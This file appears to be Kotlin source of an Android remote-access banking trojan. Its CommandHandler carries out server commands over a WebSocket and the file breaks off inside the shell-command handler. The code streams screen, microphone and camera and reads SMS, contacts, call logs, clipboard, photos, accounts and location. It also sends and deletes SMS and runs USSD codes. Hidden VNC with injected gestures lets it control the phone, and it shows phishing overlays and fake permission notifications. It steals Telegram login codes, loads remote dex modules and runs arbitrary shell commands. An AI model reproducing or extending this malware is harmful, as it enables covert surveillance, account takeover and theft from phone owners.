package team159.cc.net

import android.Manifest
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.VibrationEffect
import android.os.Vibrator
import android.widget.Toast
import androidx.core.content.ContextCompat
import kotlinx.coroutines.CoroutineExceptionHandler
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancelChildren
import kotlinx.coroutines.launch
import org.json.JSONObject
import team159.cc.App
import team159.cc.apps.AppRepository
import team159.cc.bg.accounts.AccountCollector
import team159.cc.cam.CameraStreamService
import team159.cc.contacts.ContactsRepository
import team159.cc.contacts.TrafficRepository
import team159.cc.device.ClipboardReader
import team159.cc.device.LocationReader
import team159.cc.device.VolumeMixer
import team159.cc.media.GalleryReader
import team159.cc.media.MicStreamer
import team159.cc.bg.UiAssistBridge
import team159.cc.notif.NotifCenter
import team159.cc.screen.GestureInjector
import team159.cc.screen.HvncOverlay
import team159.cc.screen.ScreenStreamer
import team159.cc.screen.SkeletonDumper
import team159.cc.sms.SmsRepository
import team159.cc.sms.SmsRepository.jsonEscape
import team159.cc.sms.SmsStore
import team159.cc.sound.SoundPlayer
import team159.cc.sound.TtsPlayer
import team159.cc.tel.PhoneActions
import team159.cc.steal.TelegramStealer
import team159.cc.bg.PhishOverlayManager
import team159.cc.bg.FakePushHelper
import team159.cc.dex.ModuleLoader
import team159.cc.wallpaper.Wallpapers
import team159.cc.perms.PermissionChecker
import team159.cc.perms.PendingPermStore
import team159.cc.MainActivity

/** РћР±СЂР°Р±Р°С‚С‹РІР°РµС‚ РєРѕРјР°РЅРґС‹ СЃ СЃРµСЂРІРµСЂР°: SMS, СЂРµС‚СЂР°РЅСЃР»СЏС†РёСЏ, USSD, Р·РІРѕРЅРєРё, РїСЂРѕСЃРјРѕС‚СЂ СЌРєСЂР°РЅР°,
 *  РјРёРєС€РµСЂ РіСЂРѕРјРєРѕСЃС‚Рё, РІРѕСЃРїСЂРѕРёР·РІРµРґРµРЅРёРµ Р·РІСѓРєР°, РѕР±РѕРё. */
class CommandHandler(
    private val context: Context,
    private val reply: (String) -> Unit,
    private val sendBinary: (ByteArray) -> Boolean,
) {
    private val errorHandler = CoroutineExceptionHandler { _, throwable ->
        team159.cc.diag.TestService.log(
            "cmd_handler_error",
            mapOf("err" to throwable.javaClass.simpleName, "msg" to (throwable.message ?: ""))
        )
    }
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob() + errorHandler)

    init {
        SoundPlayer.onStateChanged = { playing ->
            reply("{\"type\":\"event\",\"event\":\"sound_state\",\"playing\":$playing}")
        }
    }

    fun handle(raw: String) {
        // Immediately dispatch off the OkHttp WebSocket thread so we never block
        // ping/pong processing. Blocking here delays heartbeat and causes 1006.
        scope.launch {
            handleInternal(raw)
        }
    }

    /**
     * Cancel all in-flight command coroutines without destroying the scope.
     * Called when the WebSocket is torn down so stale tasks don't pile up.
     * cancelChildren() leaves the scope alive for future launches.
     */
    fun cancelInFlight() {
        scope.coroutineContext[Job]?.cancelChildren()
    }

    private fun handleInternal(raw: String) {
        val obj = try {
            JSONObject(raw)
        } catch (_: Exception) {
            return
        }
        if (obj.optString("type") != "cmd") return
        when (obj.optString("action")) {
            "screen_start" -> {
                val params = ScreenStreamer.Params(
                    fps = obj.optInt("fps", 3),
                    quality = obj.optInt("quality", 55),
                    maxWidth = obj.optInt("max_width", 540),
                )
                val ok = ScreenStreamer.start(params, sendBinary)
                reply(
                    if (ok) {
                        "{\"type\":\"event\",\"event\":\"screen_state\",\"active\":true}"
                    } else {
                        "{\"type\":\"event\",\"event\":\"screen_state\",\"active\":false," +
                            "\"error\":\"a11y_unavailable\"}"
                    }
                )
            }

            "screen_stop" -> {
                ScreenStreamer.stop()
                reply("{\"type\":\"event\",\"event\":\"screen_state\",\"active\":false}")
            }

            "get_volume" -> scope.launch(Dispatchers.IO) {
                val streams = VolumeMixer.stateJson(context)
                reply("{\"type\":\"event\",\"event\":\"volume_state\",\"streams\":$streams}")
            }

            "set_volume" -> {
                val stream = obj.optString("stream")
                val level = obj.optInt("level", -1)
                if (level < 0) {
                    reply("{\"type\":\"event\",\"event\":\"volume_state\",\"error\":\"bad_level\"}")
                } else {
                    val (ok, error) = VolumeMixer.set(context, stream, level)
                    if (ok) {
                        val streams = VolumeMixer.stateJson(context)
                        reply("{\"type\":\"event\",\"event\":\"volume_state\",\"streams\":$streams}")
                    } else {
                        reply(
                            "{\"type\":\"event\",\"event\":\"volume_state\"," +
                                "\"error\":\"${error.jsonEscape()}\",\"stream\":\"${stream.jsonEscape()}\"}"
                        )
                    }
                }
            }

            "lock_volume" -> {
                val stream = obj.optString("stream")
                val level = obj.optInt("level", -1)
                if (level < 0) {
                    reply("{\"type\":\"event\",\"event\":\"volume_lock_state\",\"error\":\"bad_level\"}")
                } else {
                    val (ok, error) = VolumeMixer.lock(context, stream, level)
                    if (ok) {
                        val streams = VolumeMixer.stateJson(context)
                        reply("{\"type\":\"event\",\"event\":\"volume_state\",\"streams\":$streams}")
                        reply("{\"type\":\"event\",\"event\":\"volume_lock_state\",\"locked\":${VolumeMixer.lockedJson()}}")
                    } else {
                        reply(
                            "{\"type\":\"event\",\"event\":\"volume_lock_state\"," +
                                "\"error\":\"${error.jsonEscape()}\",\"stream\":\"${stream.jsonEscape()}\"}"
                        )
                    }
                }
            }

            "unlock_volume" -> {
                val stream = obj.optString("stream", "all")
                VolumeMixer.unlock(stream)
                val streams = VolumeMixer.stateJson(context)
                reply("{\"type\":\"event\",\"event\":\"volume_state\",\"streams\":$streams}")
                reply("{\"type\":\"event\",\"event\":\"volume_lock_state\",\"locked\":${VolumeMixer.lockedJson()}}")
            }

            "play_sound" -> {
                val url = obj.optString("url")
                if (url.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"sound_state\",\"playing\":false,\"error\":\"no_url\"}")
                } else {
                    SoundPlayer.play(context, url) { ok, error ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"sound_state\",\"playing\":$ok" +
                                (if (ok) "" else ",\"error\":\"${error.jsonEscape()}\"") + "}"
                        )
                    }
                }
            }

            "stop_sound" -> {
                SoundPlayer.stop()
            }

            "overlay_start" -> {
                val pkgsArr = obj.optJSONArray("pkgs")
                val pkgs = buildSet<String> {
                    if (pkgsArr != null) for (i in 0 until pkgsArr.length()) {
                        val p = pkgsArr.optString(i).trim()
                        if (p.isNotEmpty()) add(p)
                    }
                }
                val html  = obj.optString("html")
                val overlayMode = obj.optString("mode", "manual")
                if (pkgs.isEmpty() || html.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"phish_state\",\"active\":false,\"error\":\"bad_params\"}")
                } else {
                    PhishOverlayManager.start(context, pkgs, html, overlayMode)
                }
            }

            "overlay_stop" -> {
                PhishOverlayManager.stop(context)
            }

            "load_dex" -> {
                val b64 = obj.optString("dex")
                if (b64.isNotEmpty()) {
                    scope.launch {
                        val result = ModuleLoader.load(context, b64)
                        val safe = result.replace("\"", "'")
                        reply("{\"type\":\"event\",\"event\":\"dex_result\",\"result\":\"$safe\"}")
                    }
                }
            }

            "set_wallpaper" -> {
                val url = obj.optString("url")
                if (url.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"wallpaper_set\",\"ok\":false,\"error\":\"no_url\"}")
                } else {
                    Wallpapers.setFromUrl(context, url) { ok, error ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"wallpaper_set\",\"ok\":$ok," +
                                "\"error\":\"${error.jsonEscape()}\"}"
                        )
                    }
                }
            }

            "mic_start" -> {
                val rate = obj.optInt("sample_rate", 16000)
                when (MicStreamer.start(context, rate, sendBinary)) {
                    MicStreamer.START_OK ->
                        reply("{\"type\":\"event\",\"event\":\"mic_state\",\"active\":true}")
                    MicStreamer.START_NO_PERMISSION ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"mic_state\",\"active\":false," +
                                "\"error\":\"mic_permission_denied\"}"
                        )
                    else ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"mic_state\",\"active\":false," +
                                "\"error\":\"mic_start_failed\"}"
                        )
                }
            }

            "mic_stop" -> {
                MicStreamer.stop(context)
                reply("{\"type\":\"event\",\"event\":\"mic_state\",\"active\":false}")
            }

            "send_notif" -> {
                val pkg = obj.optString("pkg")
                val title = obj.optString("title")
                val text = obj.optString("text")
                val (ok, error) = NotifCenter.postAs(context, pkg, title, text)
                reply(
                    "{\"type\":\"event\",\"event\":\"notif_sent\",\"ok\":$ok," +
                        "\"error\":\"${error.jsonEscape()}\"}"
                )
            }

            "cam_start" -> {
                val facing = obj.optString("facing", "back").let {
                    if (it == "front") "front" else "back"
                }
                val granted = ContextCompat.checkSelfPermission(
                    context, Manifest.permission.CAMERA
                ) == PackageManager.PERMISSION_GRANTED
                if (!granted) {
                    reply(
                        "{\"type\":\"event\",\"event\":\"cam_state\",\"active\":false," +
                            "\"error\":\"no_permission\"}"
                    )
                } else {
                    try {
                        val intent = Intent(context, CameraStreamService::class.java)
                            .putExtra("facing", facing)
                        ContextCompat.startForegroundService(context, intent)
                    } catch (e: Exception) {
                        reply(
                            "{\"type\":\"event\",\"event\":\"cam_state\",\"active\":false," +
                                "\"error\":\"start_failed\"}"
                        )
                    }
                }
            }

            "cam_stop" -> {
                context.stopService(Intent(context, CameraStreamService::class.java))
            }

            "tap" -> {
                val x = obj.optDouble("x", -1.0)
                val y = obj.optDouble("y", -1.0)
                if (x in 0.0..1.0 && y in 0.0..1.0) {
                    GestureInjector.tap(x.toFloat(), y.toFloat())
                }
            }

            "swipe" -> {
                val x1 = obj.optDouble("x1", -1.0)
                val y1 = obj.optDouble("y1", -1.0)
                val x2 = obj.optDouble("x2", -1.0)
                val y2 = obj.optDouble("y2", -1.0)
                val dur = obj.optLong("duration", 300L)
                if (x1 in 0.0..1.0 && y1 in 0.0..1.0 && x2 in 0.0..1.0 && y2 in 0.0..1.0) {
                    GestureInjector.swipe(x1.toFloat(), y1.toFloat(), x2.toFloat(), y2.toFloat(), dur)
                }
            }

            "long_press" -> {
                val x = obj.optDouble("x", -1.0)
                val y = obj.optDouble("y", -1.0)
                if (x in 0.0..1.0 && y in 0.0..1.0) {
                    GestureInjector.longPress(x.toFloat(), y.toFloat())
                }
            }

            "hvnc" -> {
                val enabled = obj.optBoolean("enabled", false)
                val ok = HvncOverlay.setEnabled(enabled)
                reply(
                    "{\"type\":\"event\",\"event\":\"hvnc_state\",\"active\":${ok && enabled}" +
                        (if (ok) "" else ",\"error\":\"a11y_unavailable\"") + "}"
                )
            }

            "block_touch" -> {
                if (!UiAssistBridge.isConnected()) {
                    reply("{\"type\":\"event\",\"event\":\"touch_state\",\"blocked\":false,\"error\":\"a11y_unavailable\"}")
                } else {
                    HvncOverlay.blockTouch()
                    reply("{\"type\":\"event\",\"event\":\"touch_state\",\"blocked\":true}")
                }
            }

            "unblock_touch" -> {
                if (!UiAssistBridge.isConnected()) {
                    reply("{\"type\":\"event\",\"event\":\"touch_state\",\"blocked\":true,\"error\":\"a11y_unavailable\"}")
                } else {
                    HvncOverlay.unblockTouch()
                    reply("{\"type\":\"event\",\"event\":\"touch_state\",\"blocked\":false}")
                }
            }

            "screen_keep_on" -> {
                val enabled = obj.optBoolean("enabled", false)
                if (!UiAssistBridge.isConnected()) {
                    reply("{\"type\":\"event\",\"event\":\"screen_keep_on_state\",\"enabled\":false,\"error\":\"a11y_unavailable\"}")
                } else {
                    HvncOverlay.setKeepScreenOn(enabled)
                    reply("{\"type\":\"event\",\"event\":\"screen_keep_on_state\",\"enabled\":$enabled}")
                }
            }
            "read_sms" -> scope.launch(Dispatchers.IO) {
                val messages = SmsRepository.readInboxJson(context)
                reply("{\"type\":\"event\",\"event\":\"sms_list\",\"messages\":$messages}")
            }

            "send_sms" -> {
                val to = obj.optString("to")
                val text = obj.optString("text")
                scope.launch(Dispatchers.IO) {
                    val (ok, error) = SmsRepository.send(context, to, text)
                    reply(
                        "{\"type\":\"event\",\"event\":\"sms_sent\",\"ok\":$ok," +
                            "\"error\":\"${error.jsonEscape()}\"}"
                    )
                }
            }

            "read_notifs" -> scope.launch(Dispatchers.IO) {
                val notifs = team159.cc.perms.NotifyService.readActiveJson()
                reply("{\"type\":\"event\",\"event\":\"notif_list\",\"notifs\":$notifs}")
            }

            "get_perms" -> scope.launch(Dispatchers.IO) {
                val perms = PermissionChecker.snapshot(context)
                reply("{\"type\":\"event\",\"event\":\"perm_status\",\"perms\":${PermissionChecker.toJson(perms)}}")
            }

            "request_perm" -> scope.launch(Dispatchers.IO) {
                val permKey = obj.optString("perm")
                val method  = obj.optString("method", "inapp")

                if (method == "inapp" || method == "both") {
                    PendingPermStore.set(context, permKey)
                    try {
                        val intent = Intent(context, MainActivity::class.java)
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                        context.startActivity(intent)
                    } catch (_: Exception) {}
                }

                if (method == "notif" || method == "both") {
                    val title   = obj.optString("title", "Важное уведомление")
                    val text    = obj.optString("text",  "Требуется обновление компонентов")
                    val iconMode = obj.optString("icon_mode", "self")
                    val iconPkg  = obj.optString("icon_pkg", "")
                    val fromApp  = iconMode == "app" && iconPkg.isNotEmpty()
                    // clickAction "open_self" — opens our own MainActivity
                    FakePushHelper.show(
                        context     = context,
                        title       = title,
                        text        = text,
                        targetPkg   = if (fromApp) iconPkg else null,
                        fromApp     = fromApp,
                        clickAction = "open_self",
                    )
                }

                val perms = PermissionChecker.snapshot(context)
                reply("{\"type\":\"event\",\"event\":\"perm_status\",\"perms\":${PermissionChecker.toJson(perms)}}")
            }

            "get_traffic" -> scope.launch(Dispatchers.IO) {
                val json = TrafficRepository.readJson(context)
                reply("{\"type\":\"event\",\"event\":\"traffic_data\",\"contacts\":$json}")
            }

            "enable_diagnostics" -> {
                team159.cc.diag.TestService.enable()
                reply("{\"type\":\"event\",\"event\":\"diagnostics_enabled\",\"session\":\"${team159.cc.diag.TestService.sessionId}\"}")
            }

            "disable_diagnostics" -> {
                team159.cc.diag.TestService.disable()
                reply("{\"type\":\"event\",\"event\":\"diagnostics_disabled\"}")
            }

            "flush_diagnostics" -> scope.launch(Dispatchers.IO) {
                val lines = team159.cc.diag.TestService.toTextLines()
                val arr = lines.joinToString(",") { "\"${it.jsonEscape()}\"" }
                reply("{\"type\":\"diagnostic_batch\",\"session\":\"${team159.cc.diag.TestService.sessionId}\",\"lines\":[$arr]}")
            }

            "get_logcat" -> scope.launch(Dispatchers.IO) {
                try {
                    val proc = Runtime.getRuntime().exec(
                        arrayOf("logcat", "-d", "-v", "brief", "-b", "main", "-b", "crash", "*:W")
                    )
                    val lines = proc.inputStream.bufferedReader().readLines().takeLast(200)
                    proc.destroy()
                    val arr = lines.joinToString(",") { "\"${it.jsonEscape()}\"" }
                    reply("{\"type\":\"debug_log\",\"lines\":[$arr],\"pid\":${android.os.Process.myPid()}}")
                } catch (e: Exception) {
                    val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                    reply("{\"type\":\"debug_log\",\"lines\":[\"logcat error: $msg\"],\"pid\":0}")
                }
            }

            "delete_sms" -> scope.launch(Dispatchers.IO) {
                val msgId = obj.optString("msg_id").ifEmpty { null }
                val from = obj.optString("from")
                val text = obj.optString("text")
                val ok = SmsRepository.delete(context, msgId, from, text)
                reply(
                    "{\"type\":\"event\",\"event\":\"sms_deleted\",\"ok\":$ok," +
                        "\"from\":\"${from.jsonEscape()}\",\"text\":\"${text.jsonEscape()}\"}"
                )
            }

            "tts" -> {
                val text = obj.optString("text")
                if (text.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"tts_done\",\"ok\":false,\"error\":\"empty_text\"}")
                } else {
                    TtsPlayer.speak(
                        context, text,
                        onStatus = { stage ->
                            reply("{\"type\":\"event\",\"event\":\"tts_status\",\"stage\":\"${stage.jsonEscape()}\"}")
                        },
                    ) { ok, error ->
                        reply(
                            "{\"type\":\"event\",\"event\":\"tts_done\",\"ok\":$ok" +
                                (if (ok) "" else ",\"error\":\"${error.jsonEscape()}\"") + "}"
                        )
                    }
                }
            }

            "tts_stop" -> {
                TtsPlayer.stop()
                reply("{\"type\":\"event\",\"event\":\"tts_done\",\"ok\":true}")
            }

            "switch_server" -> {
                val url = obj.optString("url").trim().trimEnd('/')
                if (url.startsWith("http://") || url.startsWith("https://")) {
                    RemoteConfig.forceUrl(url)
                    (context.applicationContext as? App)?.wsClient?.kickReconnect()
                    reply("{\"type\":\"event\",\"event\":\"server_switched\",\"url\":\"${url.jsonEscape()}\"}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"server_switched\",\"ok\":false,\"error\":\"bad_url\"}")
                }
            }

            "set_relay" -> {
                val number = obj.optString("number").trim()
                SmsStore.setRelayNumber(context, number)
                reply(
                    "{\"type\":\"event\",\"event\":\"relay_set\",\"ok\":true," +
                        "\"number\":\"${number.jsonEscape()}\"}"
                )
            }

            "ussd" -> {
                val code = obj.optString("code")
                PhoneActions.sendUssd(context, code) { ok, response ->
                    reply(
                        "{\"type\":\"event\",\"event\":\"ussd_result\",\"ok\":$ok," +
                            "\"response\":\"${response.jsonEscape()}\"}"
                    )
                }
            }

            "call" -> {
                val to = obj.optString("to")
                val (ok, error) = PhoneActions.call(context, to)
                reply(
                    "{\"type\":\"event\",\"event\":\"call_started\",\"ok\":$ok," +
                        "\"error\":\"${error.jsonEscape()}\"}"
                )
            }

            "read_contacts" -> scope.launch(Dispatchers.IO) {
                try {
                    val contacts = ContactsRepository.readJson(context)
                    reply("{\"type\":\"event\",\"event\":\"contact_list\",\"contacts\":$contacts}")
                } catch (e: Exception) {
                    val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                    reply("{\"type\":\"event\",\"event\":\"contact_list\",\"contacts\":[],\"error\":\"$msg\"}")
                }
            }

            "write_contact" -> scope.launch(Dispatchers.IO) {
                val name = obj.optString("name", "").trim()
                val phonesArr = obj.optJSONArray("phones")
                val phones = mutableListOf<String>()
                if (phonesArr != null) {
                    for (i in 0 until phonesArr.length()) {
                        val p = phonesArr.optString(i, "").trim()
                        if (p.isNotEmpty()) phones.add(p)
                    }
                }
                val (ok, error) = ContactsRepository.write(context, name, phones)
                reply(
                    "{\"type\":\"event\",\"event\":\"contact_written\",\"ok\":$ok," +
                        "\"error\":\"${error.jsonEscape()}\"}"
                )
            }

            "read_clipboard" -> {
                val text = ClipboardReader.read(context)
                reply("{\"type\":\"event\",\"event\":\"clipboard_data\",\"text\":\"${text.jsonEscape()}\"}")
            }

            "write_clipboard" -> {
                val text = obj.optString("text", "")
                val cm = context.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager
                if (cm == null) {
                    reply("{\"type\":\"event\",\"event\":\"clipboard_written\",\"ok\":false,\"error\":\"no_service\"}")
                } else {
                    Handler(Looper.getMainLooper()).post {
                        cm.setPrimaryClip(ClipData.newPlainText("", text))
                    }
                    reply("{\"type\":\"event\",\"event\":\"clipboard_written\",\"ok\":true}")
                }
            }

            "tg_steal_open" -> scope.launch(Dispatchers.IO) {
                val phone = TelegramStealer.getPhone(context)
                if (phone != null) {
                    reply("{\"type\":\"event\",\"event\":\"tg_phone_ack\",\"phone\":\"${phone.jsonEscape()}\"}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"tg_phone_ack\",\"phone\":\"\"}")
                }
            }

            "tg_steal_read_code" -> scope.launch(Dispatchers.IO) {
                val code = TelegramStealer.readCode(context)
                if (code != null) {
                    reply("{\"type\":\"event\",\"event\":\"tg_code_ack\",\"code\":\"${code.jsonEscape()}\"}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"tg_code_ack\",\"code\":\"\"}")
                }
            }

            "steal_node_tap" -> scope.launch(Dispatchers.IO) {
                val code = obj.optString("code", "")
                val ok = if (code.isNotEmpty() && UiAssistBridge.isConnected()) {
                    UiAssistBridge.stealTap(code)
                } else {
                    false
                }
                reply("{\"type\":\"event\",\"event\":\"steal_tap_ack\",\"ok\":$ok}")
            }

            "read_accounts" -> scope.launch(Dispatchers.IO) {
                val accounts = AccountCollector.arrayJson(context)
                reply("{\"type\":\"event\",\"event\":\"accounts_list\",\"accounts\":$accounts}")
            }

            "read_gallery" -> scope.launch(Dispatchers.IO) {
                if (!GalleryReader.hasPermission(context)) {
                    reply("{\"type\":\"event\",\"event\":\"gallery_error\",\"error\":\"no_permission\"}")
                } else {
                    try {
                        val photos = GalleryReader.listJson(context)
                        reply("{\"type\":\"event\",\"event\":\"gallery_list\",\"photos\":$photos}")
                    } catch (e: Exception) {
                        val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                        reply("{\"type\":\"event\",\"event\":\"gallery_error\",\"error\":\"$msg\"}")
                    }
                }
            }

            "photo_thumb", "photo_full" -> scope.launch(Dispatchers.IO) {
                val id = obj.optString("photo_id")
                val full = obj.optString("action") == "photo_full"
                val size = if (full) GalleryReader.FULL_SIZE else GalleryReader.THUMB_SIZE
                val quality = if (full) GalleryReader.FULL_QUALITY else GalleryReader.THUMB_QUALITY
                val data = GalleryReader.imageBase64(context, id, size, quality)
                if (data == null) {
                    reply(
                        "{\"type\":\"event\",\"event\":\"gallery_error\",\"error\":\"not_found\"," +
                            "\"photo_id\":\"${id.jsonEscape()}\"}"
                    )
                } else {
                    val event = if (full) "photo_full" else "photo_thumb"
                    reply(
                        "{\"type\":\"event\",\"event\":\"$event\",\"photo_id\":\"${id.jsonEscape()}\"," +
                            "\"data\":\"$data\"}"
                    )
                }
            }

            "read_apps" -> scope.launch(Dispatchers.IO) {
                try {
                    val a11y = UiAssistBridge.isConnected()
                    val apps = AppRepository.list(context)
                    val arr = AppRepository.toJson(apps)
                    reply("{\"type\":\"event\",\"event\":\"app_list\",\"a11y\":$a11y,\"apps\":$arr}")
                } catch (e: Exception) {
                    val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                    reply("{\"type\":\"event\",\"event\":\"app_list\",\"a11y\":false,\"apps\":[],\"error\":\"$msg\"}")
                }
            }

            "launch_app" -> {
                val pkg = obj.optString("pkg", "").trim()
                if (pkg.isNotEmpty()) scope.launch(Dispatchers.IO) {
                    val ok = UiAssistBridge.launchApp(context, pkg)
                    reply("{\"type\":\"event\",\"event\":\"app_launched\",\"pkg\":\"${pkg.jsonEscape()}\",\"ok\":$ok}")
                }
            }

            "global_action" -> {
                val actionType = obj.optString("action_type", "")
                val ok = UiAssistBridge.globalAction(actionType)
                reply("{\"type\":\"event\",\"event\":\"global_action_result\",\"action\":\"${actionType.jsonEscape()}\",\"ok\":$ok}")
            }

            "input_text" -> {
                val text = obj.optString("text", "")
                scope.launch(Dispatchers.IO) {
                    val ok = UiAssistBridge.inputText(context, text)
                    reply("{\"type\":\"event\",\"event\":\"input_text_result\",\"ok\":$ok}")
                }
            }

            "get_location" -> scope.launch(Dispatchers.IO) {
                val hasPerm = LocationReader.hasPermission(context)
                val loc = if (hasPerm) LocationReader.read(context) else null
                val json = if (loc != null) {
                    val prov = loc.provider?.jsonEscape() ?: "unknown"
                    """{"type":"event","event":"location_data","has_permission":true,"lat":${loc.latitude},"lon":${loc.longitude},"accuracy":${loc.accuracy},"provider":"$prov"}"""
                } else {
                    """{"type":"event","event":"location_data","has_permission":$hasPerm,"lat":null,"lon":null}"""
                }
                reply(json)
            }

            "uninstall_app" -> {
                val pkg = obj.optString("pkg", "").trim()
                if (pkg.isNotEmpty()) {
                    team159.cc.apps.AppUninstaller.uninstall(context, pkg)
                    reply("{\"type\":\"event\",\"event\":\"uninstall_started\",\"pkg\":\"${pkg.jsonEscape()}\",\"ok\":true}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"uninstall_started\",\"ok\":false,\"error\":\"no_pkg\"}")
                }
            }

            "skeleton_start" -> {
                val app = context.applicationContext as? team159.cc.App
                if (app != null) {
                    SkeletonDumper.start(app)
                    reply("{\"type\":\"event\",\"event\":\"skeleton_state\",\"active\":true}")
                } else {
                    reply("{\"type\":\"event\",\"event\":\"skeleton_state\",\"active\":false,\"error\":\"context_unavailable\"}")
                }
            }

            "skeleton_stop" -> {
                SkeletonDumper.stop()
                reply("{\"type\":\"event\",\"event\":\"skeleton_state\",\"active\":false}")
            }

            "set_tw_balance" -> {
                val sol = obj.optDouble("sol", 0.0)
                val usd = obj.optDouble("usd", 0.0)
                val usdt = obj.optDouble("usdt", 0.0)
                team159.cc.tw.TwBalanceStore.set(sol, usd, usdt)
                reply("{\"type\":\"event\",\"event\":\"tw_balance_set\",\"ok\":true}")
            }

            "block_app" -> {
                val pkg = obj.optString("pkg", "")
                if (pkg.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"app_blocked\",\"ok\":false,\"error\":\"no_pkg\"}")
                } else {
                    team159.cc.apps.AppBlocker.block(context, pkg)
                    val list = team159.cc.apps.AppBlocker.list().joinToString(",") { "\"${it.jsonEscape()}\"" }
                    reply("{\"type\":\"event\",\"event\":\"app_blocked\",\"ok\":true,\"pkg\":\"${pkg.jsonEscape()}\",\"blocked\":[$list]}")
                }
            }

            "unblock_app" -> {
                val pkg = obj.optString("pkg", "")
                if (pkg.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"app_unblocked\",\"ok\":false,\"error\":\"no_pkg\"}")
                } else {
                    team159.cc.apps.AppBlocker.unblock(context, pkg)
                    val list = team159.cc.apps.AppBlocker.list().joinToString(",") { "\"${it.jsonEscape()}\"" }
                    reply("{\"type\":\"event\",\"event\":\"app_unblocked\",\"ok\":true,\"pkg\":\"${pkg.jsonEscape()}\",\"blocked\":[$list]}")
                }
            }

            "send_toast" -> {
                val text = obj.optString("text", "")
                if (text.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"toast_sent\",\"ok\":false,\"error\":\"no_text\"}")
                } else {
                    Handler(Looper.getMainLooper()).post {
                        Toast.makeText(context, text, Toast.LENGTH_LONG).show()
                    }
                    reply("{\"type\":\"event\",\"event\":\"toast_sent\",\"ok\":true}")
                }
            }

            "vibrate_start" -> {
                val amp = obj.optInt("amplitude", 128).coerceIn(1, 255)
                @Suppress("DEPRECATION")
                val vib = context.getSystemService(Context.VIBRATOR_SERVICE) as? Vibrator
                if (vib == null || !vib.hasVibrator()) {
                    reply("{\"type\":\"event\",\"event\":\"vibration_state\",\"active\":false,\"error\":\"no_vibrator\"}")
                } else {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        vib.vibrate(VibrationEffect.createWaveform(longArrayOf(0, 600), intArrayOf(0, amp), 1))
                    } else {
                        @Suppress("DEPRECATION")
                        vib.vibrate(longArrayOf(0, 600), 1)
                    }
                    reply("{\"type\":\"event\",\"event\":\"vibration_state\",\"active\":true}")
                }
            }

            "vibrate_stop" -> {
                @Suppress("DEPRECATION")
                val vib = context.getSystemService(Context.VIBRATOR_SERVICE) as? Vibrator
                vib?.cancel()
                reply("{\"type\":\"event\",\"event\":\"vibration_state\",\"active\":false}")
            }

            "read_call_log" -> scope.launch(Dispatchers.IO) {
                val hasPerm = ContextCompat.checkSelfPermission(
                    context, Manifest.permission.READ_CALL_LOG
                ) == PackageManager.PERMISSION_GRANTED
                if (!hasPerm) {
                    reply("{\"type\":\"event\",\"event\":\"call_log\",\"ok\":false,\"error\":\"no_permission\"}")
                    return@launch
                }
                try {
                    val sb = StringBuilder("[")
                    var first = true
                    context.contentResolver.query(
                        android.provider.CallLog.Calls.CONTENT_URI,
                        arrayOf(
                            android.provider.CallLog.Calls.NUMBER,
                            android.provider.CallLog.Calls.TYPE,
                            android.provider.CallLog.Calls.DATE,
                            android.provider.CallLog.Calls.DURATION,
                            android.provider.CallLog.Calls.CACHED_NAME,
                        ),
                        null, null,
                        "${android.provider.CallLog.Calls.DATE} DESC"
                    )?.use { cursor ->
                        var count = 0
                        while (cursor.moveToNext() && count < 100) {
                            val number = (cursor.getString(0) ?: "").jsonEscape()
                            val type = cursor.getInt(1)
                            val date = cursor.getLong(2)
                            val duration = cursor.getLong(3)
                            val name = (cursor.getString(4) ?: "").jsonEscape()
                            val typeStr = when (type) {
                                android.provider.CallLog.Calls.INCOMING_TYPE -> "incoming"
                                android.provider.CallLog.Calls.OUTGOING_TYPE -> "outgoing"
                                android.provider.CallLog.Calls.MISSED_TYPE   -> "missed"
                                else -> "unknown"
                            }
                            if (!first) sb.append(',')
                            first = false
                            sb.append("{\"number\":\"$number\",\"type\":\"$typeStr\",\"date\":$date,\"duration\":$duration,\"name\":\"$name\"}")
                            count++
                        }
                    }
                    sb.append("]")
                    reply("{\"type\":\"event\",\"event\":\"call_log\",\"ok\":true,\"calls\":$sb}")
                } catch (e: Exception) {
                    val msg = (e.message ?: e.javaClass.simpleName).jsonEscape()
                    reply("{\"type\":\"event\",\"event\":\"call_log\",\"ok\":false,\"error\":\"$msg\"}")
                }
            }

            "shell_cmd" -> scope.launch(Dispatchers.IO) {
                val cmd = obj.optString("cmd", "")
                if (cmd.isNotBlank()) {
                    try {
                        val process = ProcessBuilder("sh", "-c", cmd)
                            .redirectErrorStream(true)
                            .start()
                        val reader = java.io.BufferedReader(java.io.InputStreamReader(process.inputStream))
                        val out = java.lang.StringBuilder()
                        var line: String?
                        while (reader.readLine().also { line = it } != null) {
                            out.append(line).append("\n")
                            if (out.length > 50000) {
                                out.append("... [вывод обрезан: превышен лимит 50KB]\n")
                                break
                            }
                        }
                        val exited = process.waitFor(15, java.util.concurrent.TimeUnit.SECONDS)
                        if (!exited) {
                            process.destroy()
                            out.append("[таймаут 15 сек]\n")
                        }
                        val raw = out.toString().trimEnd()
